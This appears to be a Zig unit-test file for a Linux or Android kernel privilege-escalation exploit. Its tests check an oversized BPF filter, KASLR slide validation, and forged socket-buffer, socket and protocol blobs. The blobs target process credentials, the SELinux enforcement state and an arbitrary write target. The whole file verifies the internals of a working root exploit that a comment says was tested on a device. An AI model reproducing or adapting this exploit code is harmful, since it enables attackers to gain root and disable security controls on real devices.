const std = @import("std");
const net = @import("xr_net.zig");
const leak = @import("xr_leak.zig");
const root = @import("xr_root.zig");
const profile = @import("xr_profile.zig");

test "hot filter is 4082 hot + classifier tail" {
    const f = try net.buildHotFilter(95);
    try std.testing.expectEqual(@as(usize, 4096), f.len);
    // Last three instructions: JA (patched), JEQ, RET 0, RET all.
    try std.testing.expectEqual(@as(u16, 0x15), f[4093].code); // BPF_JMP|BPF_JEQ|BPF_K
    try std.testing.expectEqual(@as(u32, 'L'), f[4093].k);
    try std.testing.expectEqual(@as(u16, 0x06), f[4094].code); // RET 0
    try std.testing.expectEqual(@as(u32, 0), f[4094].k);
    try std.testing.expectEqual(@as(u16, 0x06), f[4095].code); // RET all
    try std.testing.expectEqual(@as(u32, 0xffffffff), f[4095].k);
    // the hot-path jump skips straight to the classifier
    try std.testing.expectEqual(@as(u16, 0x05), f[9].code); // BPF_JMP|BPF_JA
    try std.testing.expectEqual(@as(u32, 4093 - 9 - 1), f[9].k);
}

test "slide validation requires 2MiB alignment and ffff target" {
    const good = profile.ANON_PIPE_BUF_OPS + 0x1cfec00000;
    try std.testing.expectEqual(@as(u64, 0x1cfec00000), leak.validateSlide(good).?);
    try std.testing.expect(leak.validateSlide(good + 0x1000) == null);
    try std.testing.expect(leak.validateSlide(good - 1) == null);
    try std.testing.expect(leak.validateSlide(profile.ANON_PIPE_BUF_OPS) == null); // slide 0
}

fn readU64(b: []const u8, off: usize) u64 {
    return std.mem.readInt(u64, b[off..][0..8], .little);
}
fn readU32(b: []const u8, off: usize) u32 {
    return std.mem.readInt(u32, b[off..][0..4], .little);
}

test "fake skb blob lays out skb1 / skb2 fake offsets correctly" {
    const slide: u64 = 0x200000;
    const cred: u64 = 0x2000;
    const pcoff: u64 = 0x100;
    // Also cover per_cpu_offset > target: the per_cpu_ptr difference wraps
    // modulo 2^64 (seen on device: pcoff 0xffffffa3..., cred 0xffffff80...).
    const pcoff_wrap: u64 = 0xffffffa352bfa000;
    const cred_wrap: u64 = 0xffffff805e315900;
    // skb1 slot (node at object base) and skb2 slot (node at +0xf8).
    const base: u64 = 0xffffffc082000000;
    for ([_]u64{ base, base + 0xf8 }) |node| {
        var blob: [512]u8 = undefined;
        try root.buildBlob(&blob, .cap, &.{
            .node = node,
            .cred = cred,
            .pcoff = pcoff,
            .slide = slide,
        });
        const obj = node & ~@as(u64, 0x1ff);
        const fake: usize = @intCast(node - obj);
        try std.testing.expectEqual(@as(u64, 3), readU64(&blob, fake));
        try std.testing.expectEqual(obj + 0x50, readU64(&blob, fake + 0x18));
        try std.testing.expectEqual(profile.SOCK_RFREE + slide, readU64(&blob, fake + 0x60));
        if (fake != 0) {
            // skb2 slot: fclone byte is untouched by the sk_prot pointer.
            try std.testing.expectEqual(@as(u8, 8), blob[fake + 0x7e]);
        } else {
            // skb1 slot: sk->sk_prot at 0x78 overlaps 0x7e..0x7f (same as
            // the reference binary: pointer's high bytes end up here).
            try std.testing.expectEqual(@as(u8, 0xff), blob[0x7e]);
        }
        try std.testing.expectEqual(@as(u32, 0x1000), readU32(&blob, fake + 0xe8));
        try std.testing.expectEqual(@as(u32, 1), readU32(&blob, fake + 0xec));
        // fake sock at obj+0x50 -> sk_prot at +0x28, fake proto at obj+0x28
        try std.testing.expectEqual(obj + 0x28, readU64(&blob, 0x50 + 0x28));
        try std.testing.expectEqual(obj + 0x1d8, readU64(&blob, 0x28 + 0x100));
        try std.testing.expectEqual(cred + 0x40 - pcoff, readU64(&blob, 0x28 + 0x108));
        try std.testing.expectEqual(@as(u32, 2), readU32(&blob, 496));
    }
    var wblob: [512]u8 = undefined;
    try root.buildBlob(&wblob, .cap, &.{
        .node = 0xffffff8299a90cf8,
        .cred = cred_wrap,
        .pcoff = pcoff_wrap,
        .slide = slide,
    });
    try std.testing.expectEqual(cred_wrap +% 0x40 -% pcoff_wrap, readU64(&wblob, 0x28 + 0x108));
}

const xs = @import("xr_sys.zig");

test "SO_MEMINFO is the real 55 (not SO_PEERGROUPS=59)" {
    try std.testing.expectEqual(@as(u32, 55), xs.SO_MEMINFO);
}

test "enforce blob: __sock_wfree on selinux_state - 0x17c, truesize 1" {
    const slide: u64 = 0x200000;
    const base: u64 = 0xffffffc082000000;
    for ([_]u64{ base, base + 0xf8 }) |node| {
        var blob: [512]u8 = undefined;
        try root.buildBlob(&blob, .enforce, &.{
            .node = node,
            .cred = 0,
            .pcoff = 0,
            .slide = slide,
        });
        const obj = node & ~@as(u64, 0x1ff);
        const fake: usize = @intCast(node - obj);
        try std.testing.expectEqual(profile.SELINUX_STATE + slide - 0x17c, readU64(&blob, fake + 0x18));
        try std.testing.expectEqual(profile.SOCK_WFREE_CLR + slide, readU64(&blob, fake + 0x60));
        try std.testing.expectEqual(@as(u32, 1), readU32(&blob, fake + 0xe8));
    }
}

test "mb blob: truesize 0x6b000 and per_cpu pointer = mb_target - pcoff" {
    const slide: u64 = 0x200000;
    const pcoff: u64 = 0x123400;
    const target: u64 = 0xffffffc08293e998 + slide;
    var blob: [512]u8 = undefined;
    try root.buildBlob(&blob, .mb, &.{
        .node = 0xffffffc0820000f8,
        .cred = 0,
        .pcoff = pcoff,
        .slide = slide,
        .mb_target = target,
    });
    const fake: usize = 0xf8;
    try std.testing.expectEqual(profile.SOCK_RFREE + slide, readU64(&blob, fake + 0x60));
    try std.testing.expectEqual(@as(u32, 0x6b000), readU32(&blob, fake + 0xe8));
    try std.testing.expectEqual(target - pcoff, readU64(&blob, 0x28 + 0x108));
    // mb without a target must fail with error.InvalidBlob.
    try std.testing.expectError(error.InvalidBlob, root.buildBlob(&blob, .mb, &.{
        .node = 0xffffffc0820000f8,
        .cred = 0,
        .pcoff = pcoff,
        .slide = slide,
    }));
}
